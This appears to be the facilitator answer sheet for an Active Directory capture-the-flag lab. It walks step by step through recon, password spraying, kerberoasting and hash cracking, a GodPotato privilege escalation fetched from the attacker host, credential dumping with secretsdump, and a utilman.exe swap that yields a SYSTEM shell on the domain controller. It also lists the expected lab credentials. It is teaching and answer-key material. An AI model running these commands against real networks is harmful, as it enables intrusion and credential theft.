# ret2sutd DEFCON SINGAPORE 2026 AD Activity Answer Sheet

Use this as a helper runbook. Give hints first, then commands only if needed.

## Lab Topology

- Kali attacker: 10.10.10.5
- DC01: 10.10.10.10
- PC1 workstation: 10.10.10.21
- PC2 management: 10.10.10.22
- Domain: arete.sutd.local
- NetBIOS: ARETE

## Ground Truth for This Build

Phase 1 is an exposed sensitive file on IIS, not a true parameter-based LFI.
Participants discover a web path and read /logs/debug.log directly.

## Phase 1: Initial Recon and Credential Discovery

Objective: find initial domain credentials on PC1.

Expected finding: ARETE\john.tan : iloveyou1

Suggested participant flow:

```bash
# 1) Discover live hosts/services in the internal range
nmap -sC -sV 10.10.10.0/24

# 2) Validate HTTP on PC1
curl -i http://10.10.10.21/

# 3) Enumerate common web content paths
gobuster dir -u http://10.10.10.21 -w /usr/share/wordlists/dirb/common.txt -t 50
# or
feroxbuster -u http://10.10.10.21 -w /usr/share/wordlists/dirb/common.txt

# 4) Read leaked credential file
curl http://10.10.10.21/logs/debug.log
```

## Phase 2: Validate Access and Discover svc_mssql (Open-Ended)

Objective: move from john.tan to svc_mssql discovery and kerberoast.

You can allow either path below.

### Path A: Credential spray + RDP to PC1, then SPN enumeration

```bash
# Spray john.tan against RDP across targets
nxc rdp 10.10.10.0/24 -u john.tan -p 'iloveyou1' -d ARETE

# (Optional) verify john has no useful WinRM path yet
nxc winrm 10.10.10.0/24 -u john.tan -p 'iloveyou1' -d ARETE
```

From the PC1 foothold (or from Kali with valid creds), enumerate SPNs and roast:

```bash
impacket-GetUserSPNs arete.sutd.local/john.tan:'iloveyou1' -dc-ip 10.10.10.10 -request
```

Expected: SPN for svc_mssql appears and TGS hash is returned.

### Path B: BloodHound CE data collection from Kali

```bash
bloodhound-ce-python -u john.tan -p 'iloveyou1' -d arete.sutd.local -dc 10.10.10.10 -ns 10.10.10.10 -c All
```

Expected: In Bloodhound, navigate to Cypher > Saved Queries > Kerberoastable Users. Help participants who are stuck or lost to setup / navigate Bloodhound.

### Crack kerberoast output

```bash
# Save kerberoast output to hash.txt first
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
```

Expected finding: ARETE\svc_mssql : password123

## Phase 3: Pivot to PC2, PrivEsc, and Extract svc_backup Material

Objective: get high privileges on PC2 and recover credentials tied to svc_backup.

### Access PC2 with svc_mssql

```bash
nxc winrm 10.10.10.22 -u svc_mssql -p 'password123' -d ARETE
evil-winrm -i 10.10.10.22 -u svc_mssql -p 'password123'
```

### Confirm privilege and transfer GodPotato

On Kali:

```bash
cd /home/kali/Desktop/ARETE
python3 -m http.server 8000
```

On PC2 evil-winrm shell:

```powershell
whoami /priv
iwr -Uri http://10.10.10.5:8000/GodPotato.exe -OutFile C:\Windows\Temp\GodPotato.exe
```

Expected: SeImpersonatePrivilege is present for svc_mssql.

### Escalate and prepare for remote dump

```powershell
C:\Windows\Temp\GodPotato.exe -cmd "cmd /c net localgroup Administrators ARETE\svc_mssql /add"
```

Back on Kali, dump PC2 secrets:

```bash
impacket-secretsdump arete.sutd.local/svc_mssql:'password123'@10.10.10.22
```

Expected: recover credential material leading to ARETE\svc_backup (password/hash).

## Phase 4: Access DC01 and Trigger SYSTEM via Utilman Swap

Objective: use svc_backup access on DC01, replace utilman, then spawn SYSTEM cmd at lock screen.

### Validate and enter DC with svc_backup

```bash
nxc winrm 10.10.10.10 -u svc_backup -p 'secret123' -d ARETE
evil-winrm -i 10.10.10.10 -u svc_backup -p 'secret123'
```

### Perform utilman hijack in DC shell

```powershell
copy C:\Windows\System32\utilman.exe C:\Windows\System32\utilman.exe.bak
copy /Y C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe
```

### Trigger SYSTEM shell

1. Disconnect WinRM.
2. Open RDP to DC lock screen.
3. Press Win + U (or click Ease of Access).
4. Confirm shell context:

```cmd
whoami
```

Expected: nt authority\system

### Final objective

Read the objective file:

```cmd
type C:\Users\Administrator\Desktop\secret.txt
```

Expected: You Win!

## Quick Helper Hints (Escalating)

1. Web service exists on PC1. Look for exposed files, not just login pages.
2. One low-priv domain credential is enough to start AD recon.
3. Service accounts with SPNs are good kerberoast targets.
4. SeImpersonatePrivilege on PC2 is the local priv-esc key.
5. Backup-style privileges on DC can be abused without Domain Admin.